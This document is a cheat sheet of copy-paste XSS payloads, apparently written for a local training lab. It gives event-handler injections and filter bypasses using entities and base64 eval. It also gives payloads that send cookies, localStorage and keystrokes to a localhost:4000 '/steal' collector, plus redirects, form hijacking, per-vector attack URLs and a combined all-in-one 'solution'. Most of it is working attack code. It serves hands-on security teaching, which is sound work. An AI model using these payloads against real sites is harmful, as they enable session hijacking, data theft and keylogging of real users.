# XSS Payloads - Complete Collection

This is a collection of XSS payloads ready to copy and paste in the laboratory.

## Index

1. [Basic Payloads](#basic-payloads)
2. [Cookie Stealing](#cookie-stealing)
3. [Event Handlers](#event-handlers)
4. [Filter Bypasses](#filter-bypasses)
5. [Advanced Payloads](#advanced-payloads)

---

## ⚠️ CRITICAL: `<script>` Tags Don't Work Here!

**THIS LAB USES `innerHTML` TO RENDER USER INPUT.**

Modern browsers **BLOCK** `<script>` tag execution when inserted via `innerHTML` for security reasons.

### ❌ What DOESN'T Work:
```html
<script>alert(1)</script>
<script>fetch(...)</script>
<script src="..."></script>
```

### ✅ What WORKS:
**Event handlers** like `onerror`, `onload`, `onfocus`, `ontoggle`, etc.

```html
<img src=x onerror=alert(1)>          ✓
<iframe src=javascript:alert(1)>      ✓
<input autofocus onfocus=alert(1)>    ✓
```

**If your payload doesn't work, make sure you're NOT using `<script>` tags!**

---

## Basic Payloads

### Simple Alert (Image with Error)
```html
<img src=x onerror=alert('XSS')>
<img src=x onerror=alert(1)>
<img src="x" onerror="alert('XSS')">
```

### Iframe with JavaScript URL
```html
<iframe src="javascript:alert('XSS')">
<iframe src=javascript:alert(1)>
```

### Body Onload
```html
<body onload=alert('XSS')>
<body onload="alert('XSS')">
```

---

## Cookie Stealing

### Method 1: Image with Fetch GET (Recommended - Simple)
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 2: Image with Fetch GET + URL
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie+'&url='+window.location.href)">
```

### Method 3: Image with Image Object
```html
<img src=x onerror="new Image().src='http://localhost:4000/steal?c='+document.cookie">
```

### Method 4: Iframe with JavaScript URL
```html
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 5: Body Onload
```html
<body onload="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 6: Input Autofocus
```html
<input autofocus onfocus="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

---

## Event Handlers

### Input Events
```html
<input autofocus onfocus=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<input onblur=alert('XSS') autofocus><input autofocus>
```

### Select Events
```html
<select autofocus onfocus=alert('XSS')>
<select onfocus=alert('XSS') autofocus>
```

### Video/Audio
```html
<video><source onerror="alert('XSS')">
<audio src=x onerror=alert('XSS')>
<video src=x onerror=alert('XSS')>
```

### Textarea
```html
<textarea autofocus onfocus=alert('XSS')>
```

### Details
```html
<details open ontoggle=alert('XSS')>
```

### Marquee (Old School)
```html
<marquee onstart=alert('XSS')>
```

### Iframe
```html
<iframe src="javascript:alert('XSS')">
<iframe src=javascript:alert(1)>
```

---

## Filter Bypasses

### Without Spaces
```html
<img/src=x/onerror=alert(1)>
<iframe/src=javascript:alert(1)>
```

### With Line Breaks
```html
<img src=x
onerror=alert(1)>

<iframe
src=javascript:alert(1)>
```

### HTML Entities
```html
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<img src=x onerror="&#x61;&#x6c;&#x65;&#x72;&#x74;(1)">
```

### Base64 + Eval
```html
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">
<iframe src="javascript:eval(atob('YWxlcnQoMSk='))">
```

### Template Literals
```html
<img src=x onerror="eval(`alert(1)`)">
<iframe src="javascript:eval(`alert(1)`)">
```

---

## Advanced Payloads

### Simple Keylogger
```html
<img src=x onerror="document.onkeypress=function(e){fetch('http://localhost:4000/steal?key='+e.key)}">
<iframe src="javascript:document.onkeypress=function(e){fetch('http://localhost:4000/steal?key='+e.key)}">
```

### Redirection
```html
<img src=x onerror="window.location='http://localhost:4000/malicious.html'">
<iframe src="javascript:window.location='http://localhost:4000/malicious.html'">
<meta http-equiv="refresh" content="0;url=http://localhost:4000/malicious.html">
```

### Form Hijacking
```html
<img src=x onerror="document.forms[0].action='http://localhost:4000/steal'">
```

### Exfiltrate LocalStorage
```html
<img src=x onerror="fetch('http://localhost:4000/steal?storage='+JSON.stringify(localStorage))">
```

---

## Payloads for Each Vector

### For Comments (Stored XSS)
```html
<!-- Test -->
<img src=x onerror=alert('XSS in comment')>

<!-- Cookie stealing -->
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

<!-- Alternative -->
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### For Search (Reflected XSS)
```html
<!-- Test -->
<img src=x onerror=alert(1)>

<!-- Cookie stealing -->
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

<!-- In browser, type in search box: -->
<img src=x onerror=alert('XSS')>
```

### For Profile Bio (Stored XSS)
```html
<!-- Test -->
<img src=x onerror=alert('XSS in profile')>

<!-- Cookie stealing -->
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

<!-- Alternative -->
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### For Error Page URL (Reflected XSS)
```
# Basic test
http://localhost:3000/error?message=<img src=x onerror=alert('XSS')>

# Cookie stealing (Method 1)
http://localhost:3000/error?message=<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

# Cookie stealing (Method 2)
http://localhost:3000/error?message=<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

---

## Testing Payloads

### Confirm Execution
```html
<img src=x onerror=alert('XSS confirmed!')>
<img src=x onerror="console.log('XSS works')">
<img src=x onerror="document.title='XSS'">
```

### View Cookies
```html
<img src=x onerror=alert(document.cookie)>
<img src=x onerror="console.log(document.cookie)">
```

### View DOM
```html
<img src=x onerror=alert(document.documentElement.outerHTML)>
```

---

## Payloads by Complexity

### Level 1: Beginner
```html
<img src=x onerror=alert(1)>
<iframe src=javascript:alert(1)>
```

### Level 2: Intermediate
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Level 3: Advanced
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie+'&url='+window.location.href+'&ref='+document.referrer+'&ua='+navigator.userAgent)">
```

---

## Tips

1. **Always test first with `<img src=x onerror=alert(1)>`** to confirm XSS works
2. **Use the attacker panel** to see stolen cookies in real-time
3. **Activate auto-refresh** in the panel to see results immediately
4. **Copy payloads exactly** - one wrong character can break everything
5. **Use Burp Suite** to modify requests and test multiple payloads quickly
6. **Remember: `<script>` tags DO NOT work in this lab** - use event handlers

---

## Challenge: Create Your Own Payload

Try to create a payload that:
- [ ] Steals cookies
- [ ] Steals localStorage
- [ ] Captures keystrokes
- [ ] Redirects to a malicious page
- [ ] All of the above in a single payload

**Solution:**
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie+'&s='+JSON.stringify(localStorage));document.onkeypress=e=>fetch('http://localhost:4000/steal?key='+e.key);setTimeout(()=>window.location='http://localhost:4000/malicious.html',5000)">
```

---

**Experiment and learn!**
